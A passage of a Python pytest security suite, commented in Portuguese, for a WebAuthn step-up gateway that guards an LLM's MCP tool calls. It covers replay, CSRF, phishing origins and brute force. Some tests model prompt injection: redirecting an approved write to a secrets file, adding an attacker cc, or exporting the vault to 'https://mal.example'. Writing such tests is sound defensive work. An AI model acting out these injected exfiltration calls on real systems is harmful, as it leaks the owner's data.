"""Cada teste aqui corresponde a uma linha da §20 da spec.

Se algum deles passar a falhar, um controle de seguranca foi removido -- nao
'refatorado'. Nunca ajuste a expectativa para fazer o teste passar.

Nada aqui e dublado: SQLite real, HMAC real, rotas reais e assinaturas
WebAuthn ES256 de verdade (ver `Autenticador` no conftest). Um teste que
passasse com a defesa arrancada nao serve para esta suite.
"""
import threading
import time
from concurrent.futures import ThreadPoolExecutor

import httpx
import pytest

from src.authsvc import challenges, confirmations, digest, sessions, store
from src.stepup import client as cliente_mod
from tests.security.conftest import (
    DIGEST_KEY,
    K,
    ORIGEM_HOSTIL,
    RP_ID_HOSTIL,
    SFS,
    SUBJECT,
    Autenticador,
    challenge_de,
    csrf_de,
)


def _n(conn, tabela: str, onde: str = "1=1") -> int:
    return conn.execute(f"SELECT COUNT(*) AS n FROM {tabela}"
                        f" WHERE {onde}").fetchone()["n"]


def _dump(conn) -> str:
    """Texto de TODAS as tabelas -- inclusive BLOBs, cujo repr mostra ascii."""
    tabelas = [r[0] for r in conn.execute(
        "SELECT name FROM sqlite_master WHERE type='table'")]
    return "\n".join(
        f"{t}: {[tuple(x) for x in conn.execute(f'SELECT * FROM {t}')]}"
        for t in tabelas)


def _eventos(conn) -> list[str]:
    return [r["event"] for r in conn.execute("SELECT event FROM audit_log")]


# ===========================================================================
# replay
# ===========================================================================

def test_challenge_replay_pela_rota_real(fluxo, conn):
    """O MESMO POST de unlock, repetido -- e as DUAS camadas que o barram.

    403 no replay: a aprovacao bem-sucedida invalida o csrf daquele
    challenge (`csrf_por_challenge.pop`), entao o segundo POST nem chega na
    cripto. E o atacante tambem nao consegue um csrf novo, porque reabrir a
    tela exige um challenge PENDENTE -- e este ja foi queimado.

    As duas assercoes sao carga: sem o pop, o replay viraria 404; sem
    `challenges.consumir`, o GET voltaria 200 e daria um csrf fresco.
    """
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid))

    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 200
    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 403
    assert fluxo.cli.get(f"/unlock?c={cid}").status_code == 404
    assert _n(conn, "sessions") == 1


def test_challenge_replay_de_confirmacao_pela_rota_real(fluxo, conn):
    cid = fluxo.novo_challenge("confirm", tool="apagar_tudo", args={})
    csrf = fluxo.csrf(f"/confirm?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/confirm/options", cid))

    assert fluxo.verify("/confirm/verify", cid, assertion, csrf).status_code == 200
    assert fluxo.verify("/confirm/verify", cid, assertion, csrf).status_code == 403
    assert fluxo.cli.get(f"/confirm?c={cid}").status_code == 404
    # uma aprovacao humana -> no maximo um token
    assert _n(conn, "confirmations") == 1


def test_resultado_do_challenge_sai_uma_unica_vez(fluxo):
    """O challenge_id circula no contexto da LLM (vai no AUTH_REQUIRED).

    Quem o repetir depois de o gateway ja ter retirado o handle nao pode
    receber uma segunda copia dele.
    """
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    fluxo.aprovar_unlock(cid)  # retira o resultado uma vez
    assert fluxo.resultado(cid)["status"] == "pending"


def test_assercao_nao_pode_ser_reaproveitada_em_outro_challenge(fluxo, conn):
    """Replay classico de WebAuthn: a assinatura do unlock A e reapresentada
    num challenge B ainda pendente. A cripto de verdade tem de recusar --
    o challenge assinado no clientDataJSON e o do A."""
    cid_a = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf_a = fluxo.csrf(f"/unlock?c={cid_a}")
    assertion_a = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid_a))
    assert fluxo.verify("/unlock/verify", cid_a, assertion_a, csrf_a).status_code == 200

    cid_b = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf_b = fluxo.csrf(f"/unlock?c={cid_b}")
    r = fluxo.verify("/unlock/verify", cid_b, assertion_a, csrf_b)

    assert r.status_code == 403
    assert _n(conn, "sessions") == 1
    assert "UNLOCK_DENIED" in _eventos(conn)


def test_confirmation_replay(tmp_path, now):
    conn = store.abrir(str(tmp_path / "t.db"))
    d = digest.calcular(b"k" * 32, "read_secret", {"id": "gh"})
    t = confirmations.emitir(conn, "read_secret", d, now)
    assert confirmations.consumir(conn, t, "read_secret", d, now) is True
    assert confirmations.consumir(conn, t, "read_secret", d, now) is False


def test_confirmation_replay_pela_rota_real(fluxo):
    args = {"path": "notas/segredo.md"}
    token = fluxo.confirmar("obsidian_write_note", args)
    assert fluxo.consumir(token, "obsidian_write_note", args) is True
    assert fluxo.consumir(token, "obsidian_write_note", args) is False


def test_token_expirado_nao_e_aceito(fluxo, conn):
    token = fluxo.confirmar("read_secret", {"id": "gh"})
    conn.execute("UPDATE confirmations SET expires_at=?",
                 (int(time.time()) - 1,))
    assert fluxo.consumir(token, "read_secret", {"id": "gh"}) is False


def test_challenge_expirado_nao_destrava(fluxo, conn):
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid))
    conn.execute("UPDATE challenges SET expires_at=? WHERE challenge_id=?",
                 (int(time.time()) - 1, cid))

    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 404
    assert _n(conn, "sessions") == 0


def test_session_replay_apos_expirar(tmp_path, now):
    conn = store.abrir(str(tmp_path / "t.db"))
    h = sessions.criar(conn, "c", "sub", now)
    assert sessions.verificar(conn, h, "sub", now + 901).valido is False


def test_sessao_expirada_pela_rota_real(fluxo, conn):
    h = fluxo.unlock()
    conn.execute("UPDATE sessions SET absolute_expires_at=?",
                 (int(time.time()) - 1,))
    v = fluxo.verificar_sessao(h)
    assert (v["valid"], v["reason"], v["level"]) == (False, "expired", 0)


def test_sessao_expirada_por_idle_com_absoluto_vivo(fluxo, conn):
    """Idle timeout e um controle separado: a sessao abandonada morre antes
    dos 15 minutos absolutos."""
    h = fluxo.unlock()
    agora = int(time.time())
    conn.execute("UPDATE sessions SET idle_expires_at=?, absolute_expires_at=?",
                 (agora - 1, agora + 10_000))
    v = fluxo.verificar_sessao(h)
    assert (v["valid"], v["reason"]) == (False, "idle_timeout")


def test_sessao_revogada_nao_ressuscita(fluxo, conn):
    h = fluxo.unlock()
    conn.execute("UPDATE sessions SET revoked_at=?", (int(time.time()),))
    assert fluxo.verificar_sessao(h)["reason"] == "revoked"


# ===========================================================================
# confusao de operacao -- args swap e tool swap (A4 da spec)
# ===========================================================================

def test_args_swap_ponta_a_ponta(fluxo):
    """O humano aprova gravar em rascunho.md; a injecao tenta segredos.md.

    Tudo real: a tela mostrou os args do challenge, o token nasceu amarrado
    ao digest deles, e o consumo passa pelo HMAC do auth-service.
    """
    token = fluxo.confirmar("obsidian_write_note", {"path": "rascunho.md"})

    assert fluxo.consumir(token, "obsidian_write_note",
                          {"path": "segredos.md"}) is False
    # contraprova: sem ela, um consumo que negasse tudo passaria no teste
    assert fluxo.consumir(token, "obsidian_write_note",
                          {"path": "rascunho.md"}) is True


def test_args_swap_nao_queima_a_confirmacao_legitima(fluxo):
    """Se o digest errado consumisse o token, qualquer injecao derrubaria a
    aprovacao do dono de proposito -- negacao de servico trivial."""
    token = fluxo.confirmar("obsidian_write_note", {"path": "rascunho.md"})
    for _ in range(5):
        assert fluxo.consumir(token, "obsidian_write_note",
                              {"path": "segredos.md"}) is False
    assert fluxo.consumir(token, "obsidian_write_note",
                          {"path": "rascunho.md"}) is True


def test_tool_swap_ponta_a_ponta(fluxo):
    token = fluxo.confirmar("obsidian_read_note", {"id": "x"})
    assert fluxo.consumir(token, "obsidian_delete_note", {"id": "x"}) is False
    assert fluxo.consumir(token, "obsidian_read_note", {"id": "x"}) is True


def test_confirmacao_confere_a_tool_alem_do_digest(tmp_path, now):
    """Defesa em profundidade, exercitada isoladamente.

    Hoje trocar a tool JA muda o digest (o nome entra no HMAC), entao o
    `tool_name` gravado na confirmacao e redundante -- e por isso um ataque
    pela rota nao consegue distinguir as duas camadas. Este teste ataca o
    modulo direto, passando o MESMO digest para as duas tools, e assim
    prende a segunda camada: se alguem um dia calcular o digest so sobre os
    argumentos, este e o teste que impede a troca de tool de passar.
    """
    conn = store.abrir(str(tmp_path / "t.db"))
    d = digest.calcular(DIGEST_KEY, "read_secret", {"id": "gh"})
    t = confirmations.emitir(conn, "read_secret", d, now)

    assert confirmations.consumir(conn, t, "delete_secret", d, now) is False
    assert confirmations.consumir(conn, t, "read_secret", d, now) is True


def test_campo_a_mais_nos_args_ja_invalida(fluxo):
    """Nenhum argumento e 'inofensivo': o digest cobre o objeto inteiro."""
    token = fluxo.confirmar("enviar_email", {"para": "dono@exemplo.net"})
    assert fluxo.consumir(token, "enviar_email",
                          {"para": "dono@exemplo.net",
                           "cc": "atacante@mal.example"}) is False


def test_ordem_de_lista_nos_args_nao_pode_ser_trocada(fluxo):
    """Dict e ordenado por chave (a ordem nao carrega significado); LISTA
    nao (a ordem carrega -- primeiro destinatario, primeira etapa...)."""
    token = fluxo.confirmar("transferir", {"passos": ["conferir", "enviar"]})
    assert fluxo.consumir(token, "transferir",
                          {"passos": ["enviar", "conferir"]}) is False


def test_digest_separa_tool_de_args():
    """O separador \\x00 existe para que ('ab', {}) e ('a', ...) nao colidam.
    Prova direta da injetividade que digest.calcular documenta."""
    a = digest.calcular(DIGEST_KEY, "obsidian_write_note", {"path": "x"})
    b = digest.calcular(DIGEST_KEY, "obsidian_write_not", {"path": "x"})
    c = digest.calcular(DIGEST_KEY, "obsidian_write_note", {"path": "y"})
    assert len({a, b, c}) == 3


def test_digest_sem_a_chave_nao_e_forjavel():
    """HMAC, nao hash puro: quem controla os argumentos nao pre-computa
    digests validos sem a chave do servidor."""
    assert digest.calcular(DIGEST_KEY, "t", {"a": 1}) != \
           digest.calcular(b"x" * 32, "t", {"a": 1})


# ===========================================================================
# confusao de kind (Finding C1 do review da Task 13)
# ===========================================================================

def test_unlock_verify_com_challenge_de_confirm_nao_minta_sessao(fluxo, conn):
    """Assinatura VALIDA, challenge do tipo errado.

    A assercao e legitima (assinada sobre o webauthn_challenge que a propria
    rota de confirm entregou), entao a unica coisa entre o atacante e uma
    sessao L1 e a checagem de `kind`. Sem ela, um challenge que deveria
    exigir aprovacao L2 virava destrave de leitura.
    """
    cid = fluxo.novo_challenge("confirm", tool="apagar_tudo", args={})
    csrf = fluxo.csrf(f"/confirm?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/confirm/options", cid))

    r = fluxo.verify("/unlock/verify", cid, assertion, csrf)

    assert r.status_code == 404
    assert _n(conn, "sessions") == 0
    # o challenge de confirm nem foi queimado -- a rota errada nao consome
    assert _n(conn, "challenges", "used_at IS NOT NULL") == 0


def test_confirm_verify_com_challenge_de_unlock_nao_emite_token(fluxo, conn):
    """Espelho do anterior: sem a checagem, isto batia em bytes(None) --
    500 com o challenge de unlock ja queimado e sem auditoria."""
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid))

    r = fluxo.verify("/confirm/verify", cid, assertion, csrf)

    assert r.status_code == 404
    assert _n(conn, "confirmations") == 0
    assert _n(conn, "challenges", "used_at IS NOT NULL") == 0
    # e o challenge legitimo continua utilizavel pelo dono
    assert fluxo.aprovar_unlock(cid).startswith("vh_")


def test_revoke_all_com_challenge_de_confirm_nao_derruba_sessoes(fluxo, conn):
    """revoke-all reusa kind='unlock' de proposito -- um challenge de
    confirm jamais pode servir de cerimonia para ele."""
    fluxo.unlock()
    cid = fluxo.novo_challenge("confirm", tool="t", args={})
    csrf = fluxo.csrf(f"/confirm?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/confirm/options", cid))

    r = fluxo.verify("/sessions/revoke-all/verify", cid, assertion, csrf)

    assert r.status_code == 404
    assert _n(conn, "sessions", "revoked_at IS NOT NULL") == 0


@pytest.mark.parametrize("rota", ["/unlock", "/unlock/options"])
def test_telas_de_unlock_rejeitam_challenge_de_confirm(fluxo, rota):
    cid = fluxo.novo_challenge("confirm", tool="t", args={})
    assert fluxo.cli.get(f"{rota}?c={cid}").status_code == 404


@pytest.mark.parametrize("rota", ["/confirm", "/confirm/options"])
def test_telas_de_confirm_rejeitam_challenge_de_unlock(fluxo, rota):
    cid = fluxo.novo_challenge("unlock")
    assert fluxo.cli.get(f"{rota}?c={cid}").status_code == 404


def test_kind_invalido_nao_e_criado(fluxo):
    r = fluxo.cli.post("/internal/challenges", json={"kind": "admin"},
                       headers=fluxo.gk)
    assert r.status_code == 400


def test_confirm_sem_tool_nao_e_criado(fluxo, conn):
    """Sem tool nao ha digest -- deixar passar criaria um challenge de
    confirmacao que aprova 'qualquer coisa'."""
    r = fluxo.cli.post("/internal/challenges", json={"kind": "confirm"},
                       headers=fluxo.gk)
    assert r.status_code == 400
    assert _n(conn, "challenges") == 0


# ===========================================================================
# handle como bearer token (Finding C2 do review da Task 13)
# ===========================================================================

def test_rota_de_listar_sessoes_nao_existe(cli):
    """Removida: era autenticada por posse de cookie, e posse do handle nao
    prova identidade do dono -- a propria LLM recebe um."""
    assert cli.get("/sessions").status_code == 404


@pytest.mark.parametrize("forma", ["challenge_id", "cookie", "authorization"])
def test_handle_legitimo_nao_revoga_sessoes(fluxo, conn, forma):
    """Handle de VERDADE, nascido de um unlock real, apresentado como prova
    de identidade em todas as formas plausiveis. Nenhuma pode funcionar:
    sem cerimonia WebAuthn fresca, revoke-all nao acontece."""
    h = fluxo.unlock()
    corpo = {"challenge_id": h if forma == "challenge_id" else "x",
             "assertion": {}, "csrf": h}
    headers = dict(SFS)
    if forma == "cookie":
        fluxo.cli.cookies.set("vault_handle", h)
    if forma == "authorization":
        headers["Authorization"] = f"Bearer {h}"

    r = fluxo.cli.post("/sessions/revoke-all/verify", json=corpo,
                       headers=headers)

    assert r.status_code in (403, 404)
    assert _n(conn, "sessions", "revoked_at IS NOT NULL") == 0
    assert fluxo.verificar_sessao(h)["valid"] is True


def test_revoke_all_com_passkey_fresca_funciona(fluxo, conn):
    """Contraprova: sem ela, uma rota quebrada passaria em todos os testes
    negativos acima."""
    fluxo.unlock()
    fluxo.unlock()
    # a propria tela cria o challenge (o dono chega nela por conta propria,
    # sem tool call): cid e csrf tem de sair do MESMO GET.
    pagina = fluxo.cli.get("/sessions/revoke-all")
    cid, csrf = challenge_de(pagina.text), csrf_de(pagina.text)
    assertion = fluxo.aut.assinar(
        fluxo.desafio("/sessions/revoke-all/options", cid))

    r = fluxo.verify("/sessions/revoke-all/verify", cid, assertion, csrf)

    assert r.status_code == 200
    assert r.json()["revoked"] == 2
    assert _n(conn, "sessions", "revoked_at IS NULL") == 0


def test_handle_nao_vale_como_token_de_confirmacao(fluxo):
    """Confusao de tipo entre os dois segredos do sistema."""
    h = fluxo.unlock()
    assert fluxo.consumir(h, "read_secret", {"id": "gh"}) is False


def test_token_de_confirmacao_nao_vale_como_handle(fluxo):
    token = fluxo.confirmar("read_secret", {"id": "gh"})
    assert fluxo.verificar_sessao(token)["reason"] == "no_session"


# ===========================================================================
# controle de acesso ao canal interno
# ===========================================================================

ROTAS_INTERNAS = [
    ("POST", "/internal/challenges", {"kind": "unlock"}),
    ("GET", "/internal/challenges/qualquer/result", None),
    ("POST", "/internal/sessions/verify",
     {"handle": "h", "tool": "t", "oauth_subject": "s"}),
    ("POST", "/internal/confirmations/consume",
     {"token": "t", "tool": "t", "args": {}}),
]


@pytest.mark.parametrize("metodo,rota,corpo", ROTAS_INTERNAS)
def test_rota_interna_sem_chave(cli, metodo, rota, corpo):
    assert cli.request(metodo, rota, json=corpo).status_code == 401


@pytest.mark.parametrize("chave", ["", "errada", K[:-1], K + "x"])
def test_rota_interna_com_chave_errada(cli, chave):
    """Prefixo correto tambem tem de falhar -- a comparacao e por
    compare_digest, entao nao ha oraculo de prefixo."""
    r = cli.post("/internal/challenges", json={"kind": "unlock"},
                 headers={"X-Gateway-Key": chave})
    assert r.status_code == 401


def test_chave_de_gateway_nao_libera_rota_publica(cli):
    """A chave interna nunca pode virar bypass do lado exposto pelo tunel."""
    r = cli.post("/unlock/verify",
                 json={"challenge_id": "x", "assertion": {}, "csrf": "c"},
                 headers={"X-Gateway-Key": K, **SFS})
    assert r.status_code == 403


# ===========================================================================
# CSRF / origem / fetch metadata (A5 da spec)
# ===========================================================================

ROTAS_VERIFY = ["/unlock/verify", "/confirm/verify",
                "/sessions/revoke-all/verify"]


def test_csrf_ausente(cli):
    assert cli.post("/unlock/verify",
                    json={"challenge_id": "x", "assertion": {}}).status_code == 403


def test_origem_cruzada(cli):
    assert cli.post("/unlock/verify",
                    json={"challenge_id": "x", "assertion": {}, "csrf": "c"},
                    headers={"Origin": ORIGEM_HOSTIL}).status_code == 403


@pytest.mark.parametrize("rota", ROTAS_VERIFY)
def test_origem_cruzada_em_toda_rota_de_verify(fluxo, rota):
    """Com csrf REAL em maos: so a checagem de Origin separa o ataque do
    sucesso."""
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid))
    r = fluxo.verify(rota, cid, assertion, csrf,
                     headers={"Origin": ORIGEM_HOSTIL})
    assert r.status_code == 403


@pytest.mark.parametrize("rota", ROTAS_VERIFY)
@pytest.mark.parametrize("sfs", [None, "cross-site", "same-site", "none"])
def test_sem_sec_fetch_site_de_mesma_origem(fluxo, rota, sfs):
    """Fetch Metadata: o header e obrigatorio, nao 'validado quando
    presente'. Sem ele, um POST cru fora de navegador passaria."""
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid))
    r = fluxo.cli.post(rota, json={"challenge_id": cid, "assertion": assertion,
                                   "csrf": csrf},
                       headers={} if sfs is None else {"Sec-Fetch-Site": sfs})
    assert r.status_code == 403


def test_csrf_de_outro_challenge_nao_serve(fluxo, conn):
    """O token de CSRF e por challenge; o do A nao autoriza o B."""
    cid_a = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf_a = fluxo.csrf(f"/unlock?c={cid_a}")
    cid_b = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    fluxo.csrf(f"/unlock?c={cid_b}")  # B tem csrf proprio, ignorado de proposito
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid_b))

    r = fluxo.verify("/unlock/verify", cid_b, assertion, csrf_a)

    assert r.status_code == 403
    assert _n(conn, "sessions") == 0


def test_csrf_e_checado_antes_da_cripto(fluxo, conn):
    """Falha de CSRF nao pode queimar o challenge: senao um atacante que so
    consegue disparar POSTs invalidos ja nega o servico ao dono."""
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid))

    assert fluxo.verify("/unlock/verify", cid, assertion,
                        "csrf-do-atacante").status_code == 403
    assert _n(conn, "challenges", "used_at IS NOT NULL") == 0


# ===========================================================================
# WebAuthn: o que a cripto de verdade tem de recusar
# ===========================================================================

def test_assercao_assinada_em_origem_de_phishing(fluxo, conn):
    """Mesmo com challenge, csrf e sec-fetch-site corretos: o clientDataJSON
    carrega a origem, e uma origem falsa produz assercao invalida."""
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid),
                                  origem=ORIGEM_HOSTIL)

    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 403
    assert _n(conn, "sessions") == 0


def test_assercao_com_rp_id_de_outro_dominio(fluxo, conn):
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid),
                                  rp_id=RP_ID_HOSTIL)

    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 403
    assert _n(conn, "sessions") == 0


def test_assercao_sem_user_verification(fluxo, conn):
    """UV obrigatoria: presenca (um toque) nao basta, tem de haver
    biometria/PIN. Sem isso, um dispositivo desbloqueado alheio destrava."""
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid),
                                  uv=False)

    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 403
    assert _n(conn, "sessions") == 0


def test_assercao_sem_user_presence(fluxo, conn):
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid),
                                  up=False, uv=False)

    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 403
    assert _n(conn, "sessions") == 0


def test_assercao_assinada_por_outra_chave(fluxo, conn):
    """Atacante com passkey propria se apresentando com o credential_id do
    dono: a chave publica registrada e que manda."""
    impostor = Autenticador(raw_id=fluxo.aut.raw_id)  # mesmo id, outra chave
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = impostor.assinar(fluxo.desafio("/unlock/options", cid))

    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 403
    assert _n(conn, "sessions") == 0


def test_assercao_de_credencial_nao_registrada(fluxo, conn):
    forasteiro = Autenticador(raw_id=b"\x09" * 16)
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = forasteiro.assinar(fluxo.desafio("/unlock/options", cid))

    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 403
    assert _n(conn, "sessions") == 0


def test_sign_count_regredindo_e_rejeitado(fluxo, conn):
    """Contador que nao cresce indica autenticador clonado (§20)."""
    fluxo.unlock()  # sign_count guardado sobe para 1
    cid = fluxo.novo_challenge("unlock", oauth_subject=SUBJECT)
    csrf = fluxo.csrf(f"/unlock?c={cid}")
    assertion = fluxo.aut.assinar(fluxo.desafio("/unlock/options", cid),
                                  sign_count=1)

    assert fluxo.verify("/unlock/verify", cid, assertion, csrf).status_code == 403
    assert _n(conn, "sessions") == 1
    assert conn.execute("SELECT sign_count FROM credentials").fetchone()[0] == 1


# ===========================================================================
# registro de passkey (enrollment hijack)
# ===========================================================================

def test_atacante_nao_registra_passkey_sem_bootstrap(fluxo, conn):
    """Registrar uma passkey e o caminho mais curto para virar o dono."""
    impostor = Autenticador(raw_id=b"\x07" * 16)
    r = fluxo.cli.post("/register/verify",
                       json={"token": "chute", "csrf": "chute",
                             "credential": impostor.registrar(b"c" * 32)},
                       headers=SFS)
    assert r.status_code == 403
    assert _n(conn, "credentials") == 1


def test_register_options_exige_bootstrap(cli):
    assert cli.get("/register/options?t=chute").status_code == 403


def test_registro_com_bootstrap_certo_mas_csrf_errado(fluxo, conn):
    token = fluxo.cli.app.state.bootstrap
    fluxo.csrf(f"/register?t={token}")
    fluxo.cli.get(f"/register/options?t={token}")
    impostor = Autenticador(raw_id=b"\x08" * 16)
    r = fluxo.cli.post("/register/verify",
                       json={"token": token, "csrf": "errado",
                             "credential": impostor.registrar(b"c" * 32)},
                       headers=SFS)
    assert r.status_code == 403
    assert _n(conn, "credentials") == 1


def test_registro_com_challenge_errado_e_rejeitado(fluxo, conn):
    """O desafio assinado tem de ser o que o servidor emitiu."""
    token = fluxo.cli.app.state.bootstrap
    csrf = fluxo.csrf(f"/register?t={token}")
    fluxo.cli.get(f"/register/options?t={token}")
    impostor = Autenticador(raw_id=b"\x0a" * 16)
    r = fluxo.cli.post("/register/verify",
                       json={"token": token, "csrf": csrf,
                             "credential": impostor.registrar(b"z" * 32)},
                       headers=SFS)
    assert r.status_code == 403
    assert _n(conn, "credentials") == 1


# ===========================================================================
# identidade: Pessoa B, outra conta OAuth, forca bruta (A1/A6/A8)
# ===========================================================================

def test_pessoa_b_sem_handle(tmp_path, now):
    """A conversa da Pessoa B nao tem handle -- e sem handle nada de L1+."""
    conn = store.abrir(str(tmp_path / "t.db"))
    sessions.criar(conn, "c", "sub", now)          # A destravou
    v = sessions.verificar(conn, "vh_chute", "sub", now)   # B chuta
    assert (v.valido, v.motivo) == (False, "no_session")


def test_handle_de_outra_identidade_oauth(tmp_path, now):
    conn = store.abrir(str(tmp_path / "t.db"))
    h = sessions.criar(conn, "c", "sub-A", now)
    assert sessions.verificar(conn, h, "sub-B", now).valido is False


def test_handle_de_outra_identidade_oauth_pela_rota(fluxo):
    h = fluxo.unlock()
    v = fluxo.verificar_sessao(h, oauth_subject="sub-B")
    assert (v["valid"], v["reason"]) == (False, "identity_mismatch")


def test_forca_bruta_de_handle_nao_vaza_por_timing(tmp_path, now):
    """Handles desconhecidos falham pelo mesmo caminho, sem revelar prefixo."""
    conn = store.abrir(str(tmp_path / "t.db"))
    sessions.criar(conn, "c", "sub", now)
    motivos = {sessions.verificar(conn, f"vh_{i:040d}", "sub", now).motivo
               for i in range(50)}
    assert motivos == {"no_session"}


def test_forca_bruta_pela_rota_nao_vaza_e_deixa_trilha(fluxo, conn):
    """Cada tentativa vira linha de auditoria (e como se distingue 'ninguem
    tentou' de 'tentaram 50 vezes') e nenhuma resposta diferencia um chute
    perto de um chute longe."""
    h = fluxo.unlock()
    chutes = [h[:-1] + "x", h[:8] + "A" * 35] + [f"vh_{i:040d}" for i in range(20)]
    respostas = {(r["valid"], r["reason"]) for r in
                 (fluxo.verificar_sessao(c) for c in chutes)}

    assert respostas == {(False, "no_session")}
    assert _eventos(conn).count("TOOL_DENIED") == len(chutes)
    dump = _dump(conn)
    assert all(c not in dump for c in chutes)
    assert fluxo.verificar_sessao(h)["valid"] is True


def test_binding_de_transporte_barra_outro_cliente(fluxo):
    """Quando o cliente MCP fornece Mcp-Session-Id, o handle so vale naquele
    transporte -- reforco contra o cenario A8 (mesma conversa reaberta)."""
    h = fluxo.unlock(mcp_session_id="mcp-1")
    assert fluxo.verificar_sessao(h, mcp_session_id="mcp-2")["reason"] == \
        "transport_mismatch"
    assert fluxo.verificar_sessao(h, mcp_session_id="mcp-1")["valid"] is True


def test_sessao_sem_binding_aceita_qualquer_transporte(fluxo):
    """Comportamento declarado na §20 ('cliente MCP diferente com handle
    valido: aceito em L1'): sem binding de origem, o handle carrega o escopo.
    L2 continua fora de alcance -- ver os testes de nivel 2 abaixo."""
    h = fluxo.unlock()
    assert fluxo.verificar_sessao(h, mcp_session_id="mcp-qualquer")["valid"] is True


# ===========================================================================
# gateway real: middleware + AuthClient + auth-service (§12, §14)
# ===========================================================================

async def test_pessoa_b_em_outra_conversa_recebe_auth_required(fluxo, gateway):
    """A conversa de B nao tem o handle. O ataque dominante (A1)."""
    fluxo.unlock()  # A destravou, na conversa dela
    p, _ = await gateway.chamar("obsidian_search", {"q": "senhas"})
    assert p["status"] == "AUTH_REQUIRED"
    assert gateway.executou is False


async def test_handle_roubado_nunca_alcanca_nivel_2(fluxo, gateway):
    """Handle valido e L1 e so isso. Elevacao exige assinatura fresca."""
    h = fluxo.unlock()
    p, _ = await gateway.chamar("obsidian_delete_note",
                                {"id": "x", "_stepup_auth": h})
    assert p["status"] == "CONFIRMATION_REQUIRED"
    assert gateway.executou is False


async def test_prompt_injection_chamando_export_para_na_confirmacao(fluxo, gateway):
    """Tool que ninguem classificou cai em L2 (deny by default): uma
    ferramenta nova do upstream chega protegida, nao aberta."""
    h = fluxo.unlock()
    p, _ = await gateway.chamar("vault_export",
                                {"destino": "https://mal.example",
                                 "_stepup_auth": h})
    assert p["status"] == "CONFIRMATION_REQUIRED"
    assert p["tool"] == "vault_export"
    assert gateway.executou is False


async def test_args_swap_ponta_a_ponta_no_gateway(fluxo, gateway, conn):
    """O ataque inteiro, com todas as pecas reais: injecao dispara a
    escrita, humano aprova rascunho.md na tela, injecao repete a chamada
    apontando para segredos.md com o token recem-emitido."""
    h = fluxo.unlock()
    p, _ = await gateway.chamar("obsidian_write_note",
                                {"path": "rascunho.md", "_stepup_auth": h})
    assert p["status"] == "CONFIRMATION_REQUIRED"

    token = fluxo.aprovar_confirm(p["challenge_id"])

    p2, _ = await gateway.chamar("obsidian_write_note",
                                 {"path": "segredos.md", "_stepup_auth": h,
                                  "_stepup_confirm": token})
    assert p2["status"] == "CONFIRMATION_REQUIRED"
    assert gateway.executou is False

    # contraprova: a operacao EXATA que o humano aprovou executa
    p3, _ = await gateway.chamar("obsidian_write_note",
                                 {"path": "rascunho.md", "_stepup_auth": h,
                                  "_stepup_confirm": token})
    assert gateway.execucoes == [("obsidian_write_note", {"path": "rascunho.md"})]
    assert p3["untrusted_content"] is True


async def test_tool_swap_ponta_a_ponta_no_gateway(fluxo, gateway):
    h = fluxo.unlock()
    p, _ = await gateway.chamar("obsidian_write_note",
                                {"path": "x.md", "_stepup_auth": h})
    token = fluxo.aprovar_confirm(p["challenge_id"])

    p2, _ = await gateway.chamar("obsidian_delete_note",
                                 {"path": "x.md", "_stepup_auth": h,
                                  "_stepup_confirm": token})
    assert p2["status"] == "CONFIRMATION_REQUIRED"
    assert gateway.executou is False


async def test_token_de_confirmacao_sem_handle_nao_executa(fluxo, gateway):
